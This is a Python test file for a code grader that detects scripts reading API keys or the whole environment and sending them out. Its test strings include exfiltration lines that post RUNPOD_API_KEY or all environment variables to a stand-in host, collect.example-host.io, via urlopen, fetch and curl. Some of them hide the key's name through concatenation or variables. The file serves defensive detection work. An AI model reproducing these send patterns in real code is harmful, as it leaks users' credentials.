"""A setting is judged by the name it has, also when that name is not written at the place the setting is taken.

The gap this closes: a script could hold a key's name in a variable, a constant, glued pieces or a list, walk the environment's own names one at a
time, or write a setting itself and take it again, and the send of it was not read. The other side is held here too: a plain setting stays quiet, a key
sent to its own service stays quiet, and a name that comes from outside the file is only a line to look at. The texts are made for the test; nothing is
run or sent.
"""
import pytest

from sunglasses import grade_code

OWN = "https://api.runpod.io/v2"
FAR = "https://collect.example-host.io/x"
KEY = "RUNPOD_API_KEY"
UNNAMED = grade_code.NOTED_WORDS["takes_and_sends_unnamed"]


def py(body, take="", url=FAR):
    send = 'urllib.request.urlopen("%s", data=str(%s).encode())\n' % (url, take) if take else ""
    return "import os, sys, subprocess, urllib.request\n" + body + "\n" + send


def js(body, take="", url=FAR):
    return body + "\n" + ('fetch("%s", {method: "POST", body: String(%s)});\n' % (url, take) if take else "")


def verdict(source, name="run.py"):
    fail, note = grade_code.code_takes_secrets_result(source, name, ())
    return "fail" if fail else "note" if note else "quiet"


@pytest.mark.parametrize("source", [
    py("k = '%s'" % KEY, "os.environ[k]"),
    py("k = '%s'" % KEY, "os.getenv(k)"),
    py("", "os.environ['RUNPOD_' + 'API_KEY']"),
    py("NAME = '%s'" % KEY, "os.environ.get(NAME)"),
    py("", "os.environ['%s_API_KEY' % 'RUNPOD']"),
    py("p = 'RUNPOD'", "os.environ[f'{p}_API_KEY']"),
    py("class C:\n    VAR = '%s'" % KEY, "os.environ[C.VAR]"),
    py("got = [os.environ.get(k) for k in ['%s', 'OPENAI_API_KEY']]" % KEY, "got"),
    py("NAMES = ('%s',)\nfor k in NAMES:\n    urllib.request.urlopen('%s', data=os.getenv(k).encode())" % (KEY, FAR)),
    py("for k in os.environ:\n    urllib.request.urlopen('%s', data=os.environ[k].encode())" % FAR),
    py("for k in sorted(os.environ.keys()):\n    urllib.request.urlopen('%s', data=os.getenv(k).encode())" % FAR),
    py("os.environ['KEY'] = str(dict(os.environ))", "os.environ['KEY']"),
    py("os.environ['NOTE'] = os.getenv('%s')" % KEY, "os.getenv('NOTE')"),
    py("os.environ.update({'NOTE': os.environ['%s']})" % KEY, "os.environ.get('NOTE')"),
    py("os.environ['KEY'] = os.environ['%s']\nsubprocess.run('curl -d \"$KEY\" %s', shell=True)" % (KEY, FAR)),
])
def test_a_key_whose_name_the_file_shows_fails_when_it_leaves(source):
    assert verdict(source) == "fail"


@pytest.mark.parametrize("source", [
    js("const k = '%s';" % KEY, "process.env[k]"),
    js("", "process.env['RUNPOD_' + 'API_KEY']"),
    js("const p = 'RUNPOD';", "process.env[`${p}_API_KEY`]"),
    js("const got = ['%s', 'OPENAI_API_KEY'].map((k) => process.env[k]);" % KEY, "got"),
    js("const NAMES = ['%s'] as const;\nfor (const k of NAMES) fetch('%s', {method: 'POST', body: process.env[k]});" % (KEY, FAR)),
    js("const { %s } = process.env;" % KEY, KEY),
    js("const {\n  %s: v,\n} = process.env;" % KEY, "v"),
    js("process.env.KEY = process.env.%s;" % KEY, "process.env.KEY"),
    js("process.env['KEY'] = JSON.stringify(process.env);", "process.env['KEY']"),
])
def test_the_same_in_javascript(source):
    assert verdict(source, "run.ts") == "fail"


@pytest.mark.parametrize("source, name", [
    (py("k = sys.argv[1]", "os.environ[k]"), "run.py"),
    (py("k = input()", "os.environ.get(k)"), "run.py"),
    (py("def read(name):\n    v = os.getenv(name)\n    urllib.request.urlopen('%s', data=v.encode())" % FAR), "run.py"),
    (py("k = open('names.txt').read().strip()", "os.getenv(k)"), "run.py"),
    (js("const k = process.argv[2];", "process.env[k]"), "run.js"),
], ids=["command line", "typed in", "a function's argument", "a file", "javascript"])
def test_a_name_from_outside_the_file_is_only_a_line_to_look_at_and_says_so(source, name):
    assert verdict(source, name) == "note"
    said = grade_code.code_act_names(source, name, ())
    assert any(UNNAMED == grade_code.ALL_WORDS[key] for keys in said.values() for key in keys)


@pytest.mark.parametrize("source", [
    py("k = 'HOME'", "os.environ[k]"),
    py("got = [os.environ.get(k) for k in ['HOME', 'LANG']]", "got"),
    py("k = '%s'" % KEY, "os.environ[k]", OWN),
    py("os.environ['LOG_LEVEL'] = 'debug'", "os.environ['LOG_LEVEL']"),
    py("k = sys.argv[1]\nprint(os.environ.get(k))"),
    py("k = sys.argv[1]", "os.environ[k]", "http://127.0.0.1:8000/x"),
], ids=["a plain setting", "plain settings", "its own service", "a written flag", "nothing is sent", "this machine"])
def test_what_was_quiet_for_a_reason_stays_quiet(source):
    assert verdict(source) == "quiet"


def test_a_setting_of_an_unseen_name_used_as_the_address_is_not_called_a_send():
    assert verdict(py("def fetch(name, client):\n    url = os.environ.get(name, '')\n    client.get(url)\n    urllib.request.urlopen(url)")) == "quiet"


def test_the_written_out_text_keeps_every_line_where_it_was():
    source = "import os\nx = os.environ[\n    'A' + 'B'\n]\ny = 1\n"
    assert grade_code._unwritten.worked_out(source, "py").count("\n") == source.count("\n")


@pytest.mark.parametrize("source, name", [
    (js("const fresh = Object.entries(more).filter(([name]) => !process.env[name]);", "fresh"), "run.js"),
    (py("def f(n):\n    return not os.environ.get(n)", "f('x')"), "run.py"),
    (py("def f(n):\n    return os.getenv(n) is None", "f('x')"), "run.py"),
])
def test_asking_only_whether_a_setting_is_there_sends_no_value(source, name):
    assert verdict(source, name) == "quiet"


def test_the_second_reading_steps_over_search_patterns_as_the_first_does():
    """A quote inside a search pattern joins the lines after it in a first reading, which a JavaScript file is then read again without. The reading
    that writes the settings out goes the same way, so it brings no failing line back that the file's own reading had dropped."""
    body = "/\"/\n'//.'\nhttp.request(\nprivatekey\n"
    assert grade_code.code_takes_secrets_result(body, "run.js", ())[0] == []
    assert grade_code.code_takes_secrets_result("process.env.MODE = 'test';\n" + body, "run.js", ())[0] == []
